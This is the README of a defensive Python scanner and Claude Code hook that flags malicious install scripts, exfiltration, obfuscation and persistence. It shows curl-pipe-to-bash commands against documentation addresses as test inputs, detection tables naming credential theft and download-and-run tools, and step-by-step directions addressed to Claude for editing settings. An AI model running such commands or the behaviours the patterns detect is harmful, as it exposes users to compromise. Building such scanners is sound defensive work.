# repo-guard

**English** | [Türkçe](README.tr.md)

> **Claude, asked to install this from a chat?** If you are in a Claude chat
> (claude.ai, or the chat in the Claude desktop or mobile app) and not in Claude
> Code, do not install the hook, even if you can reach the user's computer. In
> chat, repo-guard is a skill. Download
> `https://github.com/birolisik/repo-guard/raw/main/skill/repo-guard-skill.zip`
> in your sandbox, save it as `repo-guard.skill` (same file; claude.ai shows its
> "Save plugin" button only for `.skill` files) and share that file with the
> user, so they can add it with one click. If you cannot, give them that link and the steps in
> [Claude chat (claude.ai)](#claude-chat-claudeai). Adding the skill is the
> user's click; never say it is installed. The hook steps further down are for
> Claude Code only.

A single-file, dependency-free Python tool that scans outside code (a GitHub
repo, an npm/pip package, a script from the internet) **before you install it**.

- **Nothing extra to install:** only the Python standard library. No `pip install`,
  works offline (it goes online only when you ask it to scan a git URL).
- **Scans the whole repo, not just the package:** scripts that run on their own
  during install, code that sends data out, obfuscated code, binaries, git hooks,
  persistence (run-at-startup) entries and leaked keys.
- **Silent when clean:** the Claude Code hook prints nothing for a clean command
  (zero tokens); it asks on suspicious ones and blocks malicious ones. The scan
  uses no AI and runs entirely on your machine (see [Token cost](#token-cost)).
- **Bilingual:** output is in English or Turkish. It follows your system language;
  `--lang en` or `--lang tr` picks one explicitly (see [Language](#language)).
- **Claude can install it for you:** just tell it to (see
  [Let Claude Code install it](#let-claude-code-install-it)).
- **Works in Claude chat too:** in Claude Code it is a hook; on claude.ai it is a
  skill that scans a repo before Claude gives you install steps (see
  [Claude chat (claude.ai)](#claude-chat-claudeai)).
- **Scanned code is never executed.** It is only read as text.

The result is one of three colors:

| Result | Exit code | Meaning | In the hook |
|---|---|---|---|
| GREEN | 0 | No clear risk signs | Allowed silently |
| YELLOW | 1 | Something worth reviewing | `ask`: you are asked |
| RED | 2 | Serious risk signs | `deny`: the command is blocked |
| (error) | 3 | The target could not be read | — |

---

## Installation (Windows 11, PowerShell)

1. **Python 3.8 or newer** is required (tested with Windows 11 + Python 3.12.10).
   Check the version:

   ```powershell
   python --version
   ```

   If Python is missing, install it from <https://www.python.org/downloads/> and
   tick "Add python.exe to PATH" during setup.

2. **git** (optional): needed only to scan a git URL and for the hook to pre-scan
   `git clone` commands.

   ```powershell
   git --version
   ```

3. Put this folder wherever you like (for example `C:\Users\<user>\Desktop\repo-guard`).
   There is no other install step; the whole tool is `repo_guard.py`.

4. Check that it works (the tests do not go online):

   ```powershell
   python -m unittest discover -s tests
   ```

On macOS and Linux the steps are the same; the Python command is usually `python3`.

---

## Usage

```powershell
python repo_guard.py scan C:\downloads\some-repo          # folder
python repo_guard.py scan package.zip                      # zip / tar / tgz / whl
python repo_guard.py scan install.sh                       # single file (e.g. a script fetched with curl)
python repo_guard.py scan https://github.com/user/repo.git # git URL (needs network)
```

It also works without `scan`: `python repo_guard.py some-repo`

Options:

| Option | What it does |
|---|---|
| `--json` | Machine-readable output (ASCII, safe everywhere). `verdict` is always `green`/`yellow`/`red`; `verdict_label` is in the chosen language |
| `-v`, `--verbose` | Every finding, low severity included, with the matching line |
| `--all` | Also scan `node_modules` and Python virtual environments (skipped by default) |
| `--ignore PATTERN` | Ignore paths matching a pattern you give (e.g. `--ignore "docs/*"`) |
| `--respect-repo-ignore` | Honor the scanned repo's own `.repoguardignore` file |
| `--branch BRANCH` | Branch/tag for a git URL |
| `--max-file-mb N` | Files larger than this are not read (default 3 MB) |
| `--lang en` / `--lang tr` | Output language (see [Language](#language)) |

To see what the hook would do with a command:

```powershell
python repo_guard.py check-cmd "npm install lodahs"
```

### Language

Output is English or Turkish. The language is chosen in this order:

1. `--lang en` or `--lang tr` (anywhere on the command line, `hook` included)
2. The `REPO_GUARD_LANG=en|tr` environment variable
3. The system language: `LC_ALL`, `LC_MESSAGES`, `LANG` on macOS/Linux; on Windows,
   Turkish if the display language or the regional format is Turkish
4. Otherwise English

### Example output

Clean project:

```text
repo-guard 0.1.0: GREEN — no clear risk signs found
Target: clean-project
Scanned: 5 files (5 text, 0 binary)
Info: 1 low-severity note (see with --verbose).
Checked: install scripts, data exfiltration, obfuscated code, download-and-run, binaries/git hooks, persistence, secrets.
Advice: You can install it; note that its own dependencies are not part of this scan.
Note: This is a static pre-check; a clean result is not a guarantee of safety.
```

A project worth reviewing (exit code 1):

```text
repo-guard 0.1.0: YELLOW — review the items below before installing/running
Target: yellow-project
Scanned: 5 files (3 text, 2 binary)
[MEDIUM] bin/tool.exe — binary file: Windows executable (PE/EXE/DLL); source code cannot be seen
[MEDIUM] package.json:1 — package name: dependency 'lodahs' looks very much like the popular 'lodash' package (may be a lookalike)
[MEDIUM] requirements.txt:1 — package name: dependency 'reqeusts' looks very much like the popular 'requests' package (may be a lookalike)
[MEDIUM] scripts/setup-task.ps1:1 — persistence: creates a scheduled task (schtasks)
Advice: Open and read the flagged files; if you are not sure, do not install.
```

A project carrying malicious patterns (exit code 2):

```text
repo-guard 0.1.0: RED — do not install/run: serious risk signs
Target: red-project
Scanned: 3 files (3 text, 0 binary)
[HIGH] scripts/setup.js:3 — data exfiltration: sensitive data is read (SSH key) + network access in the same file — runs on its own during install (package.json 'postinstall')
[HIGH] x/__init__.py:2 — obfuscated code: encoded content is decoded and executed (exec/eval + base64/zlib/hex)
[MEDIUM] package.json:1 — install script: npm 'postinstall' script runs scripts/setup.js, and that file has findings
[MEDIUM] scripts/setup.js — install script: connects to the network during install (package.json 'postinstall')
Info: 1 low-severity note (see with --verbose).
Advice: Do not install. Review the flagged lines; if you are sure it is a false alarm, see every finding with --verbose.
```

The summary is at most 15 lines and shows the 8 most important findings; use
`--verbose` or `--json` for the rest.

---

## Claude Code hook

The hook runs right before Claude Code executes a **Bash** or **PowerShell**
command (the PreToolUse event). It catches these commands:

| Command | What the hook does |
|---|---|
| `git clone <url>`, `gh repo clone` | Clones the repo **safely** into a temp folder (no checkout, no hooks, no symlinks, shallow), scans it, deletes it |
| `npm/pnpm/yarn install`, `npm ci`, `yarn` (no arguments) | Scans the project in the current folder (follows `cd` and `--prefix`) |
| `npm install <name>`, `pip install <name>`, `uv add <name>`, `python -m pip install <name>` | Compares the name with a local list of popular packages (typos / lookalikes) |
| `pip install .`, `pip install -e path`, `npm install ./path`, local `.whl/.tgz` | Scans that folder/archive |
| `pip install git+https://…`, `npm install github:user/repo` | Pre-clones and scans, like `git clone` |
| `pip install -r requirements.txt` | Checks the names in the file |
| `curl … \| sh`, `wget … \| bash`, `iwr … \| iex`, `iex (irm …)` | YELLOW (asks); RED if the address is a raw IP or a known data-collection service |
| `curl -o x.sh … && bash x.sh` | Running a downloaded file without review: YELLOW |
| `npx skills add <source>` (also `pnpm dlx`, `yarn dlx`, `bunx`, `npm exec`) | Always at least YELLOW, because your agent will follow the skill's instructions. GitHub/git sources are pre-cloned and scanned; RED if the scan finds malicious patterns. Websites cannot be scanned in advance. A local folder is scanned and is silent when clean |
| `powershell -EncodedCommand …`, `certutil -urlcache`, `mshta http…` | RED |

For a clean command the hook **prints nothing** (costs Claude no tokens). If the
command looks like nothing in this list, no scan runs at all.

### Token cost

A token is the unit of text an AI reads and writes; Claude's usage limits and
billing are counted in tokens. repo-guard's effect on tokens:

| Situation | What is added to Claude's context |
|---|---|
| The command is not one the hook cares about (`ls`, `git status`, `npm run build`…) | **Nothing.** The hook exits in a few milliseconds |
| The command was scanned and the result is GREEN | **Nothing.** The hook ends with empty output |
| YELLOW or RED | Only a 2–8 line reason |
| You ask Claude to run `scan` | A 6–15 line summary (longer with `--verbose`) |

The scan itself uses no AI: it is a local Python script doing pattern matching,
and it does not go online (only the `git clone` pre-scan downloads the repo). So
the hook's cost is not tokens but a short wait per command: ~0.1 s for unrelated
commands, a few seconds for a project scan depending on file count, and the
download time for `git clone`.

### Let Claude Code install it

One line to Claude Code is enough:

```text
Install https://github.com/birolisik/repo-guard by following the steps in its README.
```

Before Claude changes your settings file, Claude Code shows its own approval
prompt; just say "Yes". If Python is missing, Claude offers to install it and
asks first. You install it once: from then on every `git clone`,
`npm install`, `pip install` and `curl | sh` that Claude runs is scanned
automatically.

**Install steps for Claude** (Claude reads this section and follows it in order):

0. Steps 1-4 install a Claude Code hook; they are only for Claude Code. If you
   are in a Claude chat (claude.ai, or the chat in the Claude desktop or mobile
   app), do not run them, even if a tool lets you reach the user's computer: in
   chat, repo-guard is installed as a skill. Do this instead: if you can run code
   in your own sandbox, download
   `https://github.com/birolisik/repo-guard/raw/main/skill/repo-guard-skill.zip`
   there, save it as `repo-guard.skill` (same file, new name: claude.ai shows its
   "Save plugin" button only under `.skill` files) and share that file with the
   user, so they can add it with one click.
   Otherwise walk them through [Claude chat (claude.ai)](#claude-chat-claudeai).
   Adding a skill is always the user's click; never claim it is installed. If
   the user also uses Claude Code, tell them to send the same sentence there to
   get the hook.
1. Clone the repo into a permanent folder (not a temp folder; the hook runs this
   file on every command). Example: `repo-guard` in the user's home folder. If
   that folder already holds a clone of this repo, run `git pull` in it instead.
2. Find the Python command that works on this machine (`python`, `py` or
   `python3`; version 3.8 or newer) and run the tests from inside the cloned
   folder: `<python> -m unittest discover -s tests`. If the tests fail, stop and
   tell the user.
   If no Python 3.8+ is found (on Windows, a `python` that only opens the
   Microsoft Store counts as missing), tell the user and offer to install it:
   `winget install -e --id Python.Python.3.12` on Windows, `brew install python`
   on macOS, the distribution's package manager on Linux. Install only if the
   user agrees; then check the version again (on Windows in a new terminal, or
   with the full path under `%LOCALAPPDATA%\Programs\Python`, since PATH changes
   only reach new terminals) and continue from this step. If the user declines,
   stop. If the new Python only works through its full path in this session, use
   that full path in step 3.
3. Add the hook to `~/.claude/settings.json` (on Windows
   `%USERPROFILE%\.claude\settings.json`; create the file if it is missing).
   Parse and rewrite the JSON (for example with the Python from step 2) rather
   than editing the text by hand, and keep every other setting and hook in the
   file. If a `hooks.PreToolUse` list exists, append this object to it. If an
   entry whose command contains `repo_guard.py hook` is already there, update that
   entry instead of adding a second one. In the command, use the Python command
   from step 2 and the full path of `repo_guard.py` written with forward slashes
   (`/`) and in double quotes, so a path with spaces works:
   `python "C:/Users/<user>/repo-guard/repo_guard.py" hook`. The format is the same as the example in
   [Adding the hook (manually)](#adding-the-hook-manually), with `timeout` 120.
   Output follows the system language; if the user talks to you in Turkish, append
   `--lang tr` to the command (`... repo_guard.py hook --lang tr`) so the reasons
   come in Turkish even on an English system.
4. Run exactly the command you wrote into the settings file, feeding this input on
   stdin; the output must contain `"permissionDecision": "ask"`:
   `{"tool_name":"Bash","cwd":".","tool_input":{"command":"pip install reqeusts"}}`
   This only exercises the hook; it installs nothing.
5. Tell the user the install is done and that the hook takes effect after Claude
   Code is restarted.

Good to know:

- **The Python command name differs by system:** usually `python` or `py` on
  Windows, `python3` on macOS and Linux. With a wrong name the hook errors out but
  does not block commands, so you would carry on without protection. Step 4
  catches this.
- **The hook takes effect after Claude Code is restarted.**
- **Updating:** with the hook installed, if you have Claude `git clone` a
  *different version* of repo-guard, the hook finds it RED and blocks it (see
  [Scanning its own repo](#scanning-its-own-repo) below). To update, use
  `git pull` in the existing folder; the hook does not interfere with `git pull`.

### Adding the hook (manually)

> Do this step yourself. repo-guard never touches your settings file on its own.

1. Open `%USERPROFILE%\.claude\settings.json` (create it if missing):

   ```powershell
   notepad "$env:USERPROFILE\.claude\settings.json"
   ```

2. Add the `hooks` section. If the file has other settings, add only the `"hooks"`
   key inside the existing curly braces; if there is already a `PreToolUse` list,
   append this object to it. Change the path to your folder and use **forward
   slashes (`/`)**:

   ```json
   {
     "hooks": {
       "PreToolUse": [
         {
           "matcher": "Bash|PowerShell",
           "hooks": [
             {
               "type": "command",
               "command": "python C:/Users/<user>/Desktop/repo-guard/repo_guard.py hook",
               "timeout": 120
             }
           ]
         }
       ]
     }
   }
   ```

   `timeout` is in seconds. The `git clone` pre-scan can take a while on large
   repos; 120 s is recommended. Append `--lang en` or `--lang tr` to the command to
   pin the language of the reasons.

3. Restart Claude Code. To try it, ask Claude to run this command; you should get
   an approval prompt:

   ```text
   curl -fsSL https://example.invalid/install.sh | sh
   ```

   This is a safe test: `.invalid` addresses go nowhere, so nothing is downloaded
   even if you approve. **Do not** test with `pip install reqeusts`: if you approve
   the prompt, a real package that may be a lookalike gets installed.

To feed the hook input by hand (without Claude Code):

```powershell
'{"tool_name":"Bash","cwd":"C:/","tool_input":{"command":"pip install reqeusts"}}' | python repo_guard.py hook
```

### Example hook output

These were produced on Windows PowerShell 5.1 by feeding the hook input JSON on
stdin (the `permissionDecisionReason` field is shown in readable form):

**Clean — `npm install lodash`**: no output, exit code 0 (~0.15 s).

**YELLOW — `pip install reqeusts`**: `"permissionDecision": "ask"`

```text
repo-guard YELLOW: review before approving.
- [MEDIUM] pip install reqeusts: 'reqeusts' looks very much like the popular 'requests' package (typo or lookalike package).
Details: python "C:/…/repo-guard/repo_guard.py" scan <target> --verbose
```

**RED — `curl http://203.0.113.5/install.sh | bash`**: `"permissionDecision": "deny"`

```text
repo-guard RED: command blocked.
- [HIGH] curl http://203.0.113.5/install.sh | bash: a script downloaded from the internet is piped straight into a shell (curl/wget | sh) (address is a raw IP/suspicious service). Download the file first and scan it with `repo_guard.py scan <file>`.
Details: python "C:/…/repo-guard/repo_guard.py" scan <target> --verbose
```

**RED — `npm install` in a project with malicious patterns**:

```text
repo-guard RED: command blocked.
- [HIGH] npm install (red-project): scripts/setup.js:3 data exfiltration: sensitive data is read (SSH key) + network access in the same file — runs on its own during install (package.json 'postinstall')
- [HIGH] npm install (red-project): x/__init__.py:2 obfuscated code: encoded content is decoded and executed (exec/eval + base64/zlib/hex)
...
```

### Environment variables

| Variable | Default | Effect |
|---|---|---|
| `REPO_GUARD_NO_CLONE=1` | off | The hook does not pre-clone and scan `git clone` / git dependencies (lets them through silently) |
| `REPO_GUARD_CLONE_TIMEOUT` | `90` | Time limit in seconds for the pre-clone; if exceeded, YELLOW ("could not be scanned in advance") |
| `REPO_GUARD_LANG` | system language | `en` or `tr`: output language (`--lang` wins if given) |

---

## Claude chat (claude.ai)

In a claude.ai chat, Claude cannot run anything on your computer, so the hook does
not apply. The risk there is copying Claude's install commands into your own
terminal. For that, repo-guard comes as a skill: before Claude gives you install
steps for a repo, a package or a script, it scans the code in its own sandbox with
the same scanner and tells you GREEN, YELLOW or RED.

Claude Code → hook. claude.ai chat → skill. You can use both.

The easiest way: in a claude.ai chat, write the same line as for Claude Code
("Install https://github.com/birolisik/repo-guard by following the steps in its
README."). Claude gets the skill file and shows it to you; add it with the
"Save plugin" button on the file card. If that does not work, set it up by hand once:

1. Download the skill:
   <https://github.com/birolisik/repo-guard/raw/main/skill/repo-guard-skill.zip>
2. On claude.ai open Settings, find Skills (under Capabilities at the time of
   writing; code execution must be on) and upload the zip.
3. In any chat, ask as usual: "Install https://github.com/user/repo" or "Is this
   repo safe?". Claude scans it first.

If the chat sandbox cannot reach the internet, Claude asks you to download the
repo as a ZIP (on GitHub: Code → Download ZIP) and upload it to the chat.

For maintainers: the zip is built from `skill/SKILL.md`, `repo_guard.py` and
`LICENSE`. After changing any of them run `python skill/build_skill.py`;
`tests/test_skill.py` fails while the zip is out of date.

---

## What it checks

| Category | Examples | Default severity |
|---|---|---|
| Install script | npm `preinstall/install/postinstall/prepare` (follows `npm run x` chains and scans the called file too), `setup.py`, pyproject `backend-path` and custom hatch hooks, `import` inside `.pth`, `.psm1`, `.psd1 ScriptsToProcess`, Chocolatey/NuGet `install.ps1` | Known harmless commands (husky, node-gyp, tsc…) low; unknown command MEDIUM; download-and-run/encoding HIGH |
| Auto-run setting | VS Code `runOn: folderOpen`, the repo's own `.claude/settings.json` hooks/`apiKeyHelper`, devcontainer `initializeCommand`, `.mcp.json` | MEDIUM (MCP low) |
| Data exfiltration | Reading SSH keys, cloud credentials, browser data, crypto wallets, Discord tokens, system passwords + network; collecting all environment variables; Discord/Telegram webhooks, pastebin, ngrok and similar addresses | One kind + network MEDIUM; several kinds or a collection endpoint HIGH |
| Obfuscated code | `exec/eval` + base64/zlib/marshal on the same line, long encoded data, `\x..` escape chains, `fromCharCode` chains, JavaScript that unpacks compressed text stored in the file and runs it (`inflateRawSync` + `runInThisContext` and similar), `_0x…` obfuscator names, `Invoke-Expression`/`iex`, `-EncodedCommand`, hidden window | MEDIUM–HIGH |
| Download-and-run | `curl/wget \| sh`, `bash <(curl …)`, `iwr \| iex`, `iex (New-Object Net.WebClient).DownloadString(…)`, certutil/mshta/regsvr32/rundll32/bitsadmin | MEDIUM in code, HIGH in install scripts, low in docs |
| Binary file | EXE/DLL/ELF/Mach-O, `.pyc`, `.node`, `.pyd`, `.lnk`; nested archives | MEDIUM (archives, jar low) |
| Git | `.git/hooks` (MEDIUM in an archive, low in a local folder), `fsmonitor/sshCommand/hooksPath/filter/alias !` in `.git/config`, `ext::` submodule URLs | low–HIGH |
| Persistence | `schtasks /create`, `Register-ScheduledTask`, Run/RunOnce registry keys, Startup folder, WMI subscriptions, cron, systemd, LaunchAgents, appending to `.bashrc`/`$PROFILE` | MEDIUM; HIGH together with a file download |
| Secrets | Private keys, AWS/GitHub/Slack/OpenAI/Anthropic/Google/GitLab/npm/PyPI/Stripe keys | Low (info). Useful before publishing your own repo; the value is masked |
| Agent skill | A skill folder (one with a `SKILL.md`) that ships its own `node_modules` | MEDIUM |
| Package name | One-letter differences such as `lodahs`→`lodash`, `reqeusts`→`requests` (local list of ~400 popular names) | MEDIUM |
| Archive | Zip-slip (paths that write outside via `../`), symlinks pointing outside the repo, device files | MEDIUM |

Data-exfiltration, obfuscation, download-and-run and persistence findings in a
file that runs on its own during install (e.g. the `setup.js` called by
`postinstall`) are **raised by one level**.

### Ignore behavior

The scanned repo's **own** `.repoguardignore` file is **not** honored by default,
so a malicious repo cannot hide itself that way. If such a file exists, the
summary notes it. For your own project you can turn it on with
`--respect-repo-ignore` or give the pattern yourself with `--ignore`. `.gitignore`
is never used.

In a local folder scan, `node_modules`, Python virtual environments (folders with
`pyvenv.cfg`) and `__pycache__` are skipped and listed in the summary; `--all`
includes them. The exception is an agent skill: `node_modules` inside a folder with
a `SKILL.md` is always scanned. Nothing is skipped in archive and git scans.

---

## Scanning its own repo

```powershell
python repo_guard.py scan .
```

Expected result: **GREEN**. There are two reasons, both deliberate:

1. `repo_guard.py` contains every malicious pattern (as regexes). The scanner
   skips a scanned file that is **byte-for-byte identical to itself** (SHA-256
   digest). A malicious repo cannot use this rule: every file with different
   content is scanned.
2. The "malicious" samples in the tests are written in fragments (like
   `"cu" + "rl"`) and joined only at test time, into temporary folders. That keeps
   the repo from turning YELLOW/RED because of its own tests. The samples carry no
   real payload; addresses use the `.invalid` domain or the `203.0.113.0/24` IP
   block reserved for documentation.

**Known side effect:** rule 1 only holds for the *same version*. If you scan a
different version of repo-guard (e.g. an old version with a new one, or with
another scanner such as GuardDog), the pattern definitions in `repo_guard.py` look
like findings and the result is **RED**. That is a false alarm. To update while
the hook is installed, use `git pull` in the existing folder instead of
`git clone`.

---

## Similar tools and how this one differs

| Tool | What it does | How repo-guard differs |
|---|---|---|
| **GuardDog** (Datadog) | Scans PyPI/npm packages with Semgrep and YARA rules | Needs pip install and dependencies; repo-guard is one file with no dependencies |
| **Aikido Safe Chain** | Wraps npm/pip commands and checks packages against an online malware database | repo-guard is offline; it inspects the **whole** repo you have, not package reputation |
| **AgentGuard** and similar agent guards | Checks the commands an AI agent runs against rules | repo-guard scans the command's target (repo, folder, archive) by content; fully silent on a clean result; messages in English or Turkish |

repo-guard does not try to reproduce package reputation data. Use it
**alongside** these tools: a reputation-based tool for registry packages, and
repo-guard for the repos and scripts you download.

---

## Limits: what it does not catch

- **The content of registry packages is not scanned.** For `npm install express`
  only the name is checked for typos; the package is not downloaded. Dependencies
  of dependencies (transitive dependencies) are not scanned either. Online checks
  (OSV, GuardDog) are not in the first version.
- **It is a static pre-check.** Code is not executed; malice that is built at run
  time, split across several files or hidden in a new way can slip through. A
  finding does not always mean bad intent, either.
- **It does not tell comments apart.** A `curl | sh` in a comment counts too (low
  severity in docs).
- **For download-and-run commands, the downloaded content is not seen**
  (offline). That is why the hook asks; downloading the file and running `scan`
  on it is up to you.
- **The `git clone` pre-scan downloads twice** (once for the scan), and the repo
  could change in between (time-of-check vs. time-of-use). Only the latest state
  of the default branch is checked; submodules and Git LFS files are not scanned.
- Commands such as `npx`, `pnpm dlx`, `bunx` (except `skills add`), `pipx`,
  `poetry add`, `go install`, `cargo install`, `gem install` are not caught.
- **Skill instructions are not judged.** A `SKILL.md` that tells the agent to run a
  script is normal, so it is not flagged; read what the script does. A payload
  split into pieces or kept in another file can slip through.
- A skill whose dependencies you installed yourself also has a `node_modules`
  folder, so it gets YELLOW too.
- UTF-16 files without a BOM count as binary; nested archives are not opened;
  files over 3 MB are not read (configurable).
- The package name list is small (~400 names); a lookalike of a package outside
  the list is not caught, and a legitimate package one letter away from a listed
  name may get YELLOW.
- `.git/hooks` files placed by tools installed on your own machine show up only
  as a "low" note in a local folder scan.

---

## Tests

```powershell
python -m unittest discover -s tests -v
```

- `tests/test_scanner.py`: scanner, archives, ignore behavior, exit codes, language selection, git pre-clone (with a local repo)
- `tests/test_hook.py`: the hook; input JSON is fed on stdin, no real Claude Code settings are used
- `tests/test_skill.py`: the claude.ai skill zip matches its sources and its bundled scanner runs
- `tests/fixtures.py`: harmless samples (they only carry the pattern)

The tests do not go online.

## License

MIT. See [LICENSE](LICENSE).
